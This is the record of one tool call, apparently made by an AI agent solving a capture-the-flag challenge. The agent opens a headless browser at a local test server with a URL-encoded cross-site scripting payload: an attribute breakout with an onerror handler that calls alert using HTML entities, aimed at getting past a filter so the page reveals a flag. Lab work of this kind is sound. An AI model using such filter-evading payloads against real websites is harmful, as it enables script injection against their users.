# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, onerror payload fires alert which blocks page load; use headless mode to auto-dismiss dialog then check page state for flag","directly_call_identifier":"xss_onerror_headless_alert_handle","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser2","timeout":30,"url":"http://127.0.0.1:32822/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20%22"}}
```

